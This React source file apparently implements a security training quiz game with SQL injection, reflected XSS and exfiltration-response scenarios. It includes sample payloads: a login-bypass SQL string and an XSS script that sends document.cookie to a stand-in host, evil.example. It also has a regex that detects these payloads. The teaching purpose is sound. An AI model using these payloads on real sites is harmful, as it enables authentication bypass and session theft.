import React, { useMemo, useState } from "react";
import { useParams, useNavigate } from "react-router-dom";

const SCENARIOS_BY_LEVEL = {
  easy: [
    {
      id: "sqli-login",
      tag: "A03:2021 · SQL Injection",
      title: "Login Bypass Investigation",
      prompt:
        "An attacker entered a payload into the login form. Test it against the vulnerable query, then pick the fix that stops it.",
      defaultPayload: "' OR '1'='1' --",
      vulnerableTemplate: (input) =>
        `SELECT * FROM users WHERE username = '${input}' AND password = '...';`,
      secureQuery: "SELECT * FROM users WHERE username = ? AND password = ?;",
      options: [
        {
          label: "Use parameterized queries (prepared statements)",
          correct: true,
          outcome:
            "Blocked: the database treats user input strictly as data, never as SQL syntax.",
        },
        {
          label: "Hide database error messages on the UI",
          correct: false,
          outcome:
            "Still vulnerable: blind SQL injection can still extract records or bypass auth.",
        },
        {
          label: "Lowercase the username before querying",
          correct: false,
          outcome:
            "Still vulnerable: quotes, boolean clauses, and comment tokens still execute.",
        },
      ],
    },
  ],
  medium: [
    {
      id: "xss-reflected",
      tag: "A03:2021 · Reflected XSS",
      title: "Search Parameter Containment",
      prompt:
        "A search query echoes back into the page. Inspect the payload and select the strongest defense.",
      defaultPayload: `<script>fetch('https://evil.example/?c='+document.cookie)</script>`,
      vulnerableTemplate: (input) => `<div>Results for: ${input}</div>`,
      secureQuery: "React JSX text binding / context-aware output encoding + CSP",
      options: [
        {
          label: "Context-aware output encoding + strict Content-Security-Policy",
          correct: true,
          outcome:
            "Blocked: script tags render as harmless text and inline execution is denied.",
        },
        {
          label: "Strip the word 'script' once with regex",
          correct: false,
          outcome:
            "Bypassable: event handlers like onerror or SVG payloads still execute.",
        },
        {
          label: "Store the search string in localStorage",
          correct: false,
          outcome:
            "Still vulnerable: DOM sinks can still execute untrusted input.",
        },
      ],
    },
  ],
  difficult: [
    {
      id: "ir-exfil",
      tag: "IR · Containment & Triage",
      title: "Active Token Exfiltration",
      prompt:
        "EDR flags anomalous outbound traffic from a service account. Choose the first containment action.",
      defaultPayload: "POST /api/export -> 185.220.101.4 (48 MB)",
      vulnerableTemplate: (input) => `ALLOW egress ${input}`,
      secureQuery: "Revoke active tokens -> Isolate host -> Rotate secrets -> Preserve logs",
      options: [
        {
          label: "Revoke session tokens, isolate the host, and preserve forensic logs",
          correct: true,
          outcome:
            "Contained: lateral movement is halted while keeping evidence for root-cause analysis.",
        },
        {
          label: "Wipe the VM immediately before capturing memory/logs",
          correct: false,
          outcome:
            "Evidence lost: volatile indicators and attack timelines are destroyed.",
        },
        {
          label: "Wait 24 hours to see if the traffic stops on its own",
          correct: false,
          outcome:
            "Escalated: attackers can pivot to persistence and privilege escalation.",
        },
      ],
    },
  ],
};

export default function Game() {
  const { level = "easy" } = useParams();
  const navigate = useNavigate();
  const normalizedLevel = SCENARIOS_BY_LEVEL[level] ? level : "easy";
  const scenarios = SCENARIOS_BY_LEVEL[normalizedLevel];

  const [idx, setIdx] = useState(0);
  const [payload, setPayload] = useState(scenarios[0].defaultPayload);
  const [tested, setTested] = useState(false);
  const [selectedOption, setSelectedOption] = useState(null);
  const [xp, setXp] = useState(0);

  const current = scenarios[idx];
  const progressPct = useMemo(
    () => ((idx + (selectedOption ? 1 : 0)) / scenarios.length) * 100,
    [idx, selectedOption, scenarios.length]
  );

  const isInjectionTriggered =
    /('|\bOR\b|<script|onerror=|POST\s+\/api)/i.test(payload);

  function handleSelectOption(opt) {
    if (selectedOption) return;
    setSelectedOption(opt);
    if (opt.correct) setXp((v) => v + 150);
  }

  function handleNext() {
    if (idx + 1 < scenarios.length) {
      const next = scenarios[idx + 1];
      setIdx((v) => v + 1);
      setPayload(next.defaultPayload);
      setTested(false);
      setSelectedOption(null);
    } else {
      navigate("/difficulty");
    }
  }

  return (
    <div
      className="game-page"
      style={{
        minHeight: "100vh",
        background: "radial-gradient(circle at top, #0b2239, #050b14)",
        color: "#e2e8f0",
        padding: "2rem",
        fontFamily: "Inter, system-ui, sans-serif",
      }}
    >
      <div style={{ maxWidth: 860, margin: "0 auto" }}>
        <div
          style={{
            display: "flex",
            justifyContent: "space-between",
            alignItems: "center",
            marginBottom: "0.75rem",
          }}
        >
          <span style={{ color: "#38bdf8", fontWeight: 700 }}>
            CyberShield Lab · {normalizedLevel.toUpperCase()}
          </span>
          <span style={{ color: "#4ade80", fontWeight: 700 }}>XP: {xp}</span>
        </div>

        <div
          className="quiz-progress-container"
          style={{
            height: 8,
            background: "#1e293b",
            borderRadius: 999,
            overflow: "hidden",
            marginBottom: "1.5rem",
          }}
        >
          <div
            className="quiz-progress"
            style={{
              width: `${progressPct}%`,
              height: "100%",
              background: "#06b6d4",
              transition: "width 200ms ease",
            }}
          />
        </div>

        <section
          style={{
            background: "#0f172a",
            border: "1px solid #1e293b",
            borderRadius: 16,
            padding: "1.5rem",
          }}
        >
          <div style={{ fontSize: 12, color: "#94a3b8", marginBottom: 4 }}>
            {current.tag}
          </div>
          <h2 style={{ margin: "0 0 0.5rem" }}>{current.title}</h2>
          <p style={{ color: "#cbd5e1", marginTop: 0 }}>{current.prompt}</p>

          <label style={{ display: "block", fontSize: 13, marginBottom: 6 }}>
            Simulated Attacker Input / Telemetry
          </label>
          <div style={{ display: "flex", gap: "0.5rem", marginBottom: "1rem" }}>
            <input
              value={payload}
              onChange={(e) => setPayload(e.target.value)}
              style={{
                flex: 1,
                padding: "0.65rem 0.85rem",
                borderRadius: 8,
                border: "1px solid #334155",
                background: "#020617",
                color: "#f8fafc",
              }}
            />
            <button
              type="button"
              onClick={() => setTested(true)}
              style={{
                background: "#0284c7",
                color: "#ffffff",
                border: "none",
                borderRadius: 8,
                padding: "0.65rem 1rem",
                fontWeight: 600,
                cursor: "pointer",
              }}
            >
              Simulate Attack
            </button>
          </div>

          <div
            style={{
              display: "grid",
              gridTemplateColumns: "repeat(auto-fit, minmax(280px, 1fr))",
              gap: "0.75rem",
              marginBottom: "1.25rem",
            }}
          >
            <div
              style={{
                background: "#020617",
                border: `1px solid ${tested && isInjectionTriggered ? "#ef4444" : "#334155"}`,
                borderRadius: 10,
                padding: "0.85rem",
                fontSize: 13,
              }}
            >
              <strong style={{ color: "#f87171" }}>Vulnerable Path</strong>
              <pre style={{ whiteSpace: "pre-wrap", margin: "0.5rem 0 0" }}>
                {current.vulnerableTemplate(payload)}
              </pre>
              {tested && (
                <div style={{ marginTop: 8, color: "#fca5a5" }}>
                  {isInjectionTriggered
                    ? "Bypass/exfiltration condition triggered in simulation."
                    : "No syntax break detected for this input."}
                </div>
              )}
            </div>

            <div
              style={{
                background: "#020617",
                border: "1px solid #16a34a66",
                borderRadius: 10,
                padding: "0.85rem",
                fontSize: 13,
              }}
            >
              <strong style={{ color: "#4ade80" }}>Hardened Defense</strong>
              <pre style={{ whiteSpace: "pre-wrap", margin: "0.5rem 0 0" }}>
                {current.secureQuery}
              </pre>
            </div>
          </div>

          <h3 style={{ fontSize: 15, marginBottom: "0.6rem" }}>
            Choose Remediation / Response
          </h3>
          <div style={{ display: "grid", gap: "0.6rem" }}>
            {current.options.map((opt) => (
              <button
                key={opt.label}
                type="button"
                disabled={!!selectedOption}
                onClick={() => handleSelectOption(opt)}
                style={{
                  textAlign: "left",
                  padding: "0.8rem 1rem",
                  borderRadius: 10,
                  border: "1px solid #334155",
                  background:
                    selectedOption?.label === opt.label
                      ? opt.correct
                        ? "#14532d"
                        : "#7f1d1d"
                      : "#1e293b",
                  color: "#ffffff",
                  cursor: selectedOption ? "default" : "pointer",
                }}
              >
                {opt.label}
              </button>
            ))}
          </div>

          {selectedOption && (
            <div
              style={{
                marginTop: "1rem",
                padding: "0.9rem 1rem",
                borderRadius: 10,
                background: "#020617",
                border: `1px solid ${selectedOption.correct ? "#22c55e" : "#ef4444"}`,
              }}
            >
              <strong>{selectedOption.outcome}</strong>
              <div style={{ marginTop: "0.75rem" }}>
                <button
                  type="button"
                  onClick={handleNext}
                  style={{
                    background: "#06b6d4",
                    color: "#020617",
                    border: "none",
                    borderRadius: 8,
                    padding: "0.6rem 1.1rem",
                    fontWeight: 700,
                    cursor: "pointer",
                  }}
                >
                  {idx + 1 < scenarios.length ? "Next Lab →" : "Back to Difficulty"}
                </button>
              </div>
            </div>
          )}
        </section>
      </div>
    </div>
  );
}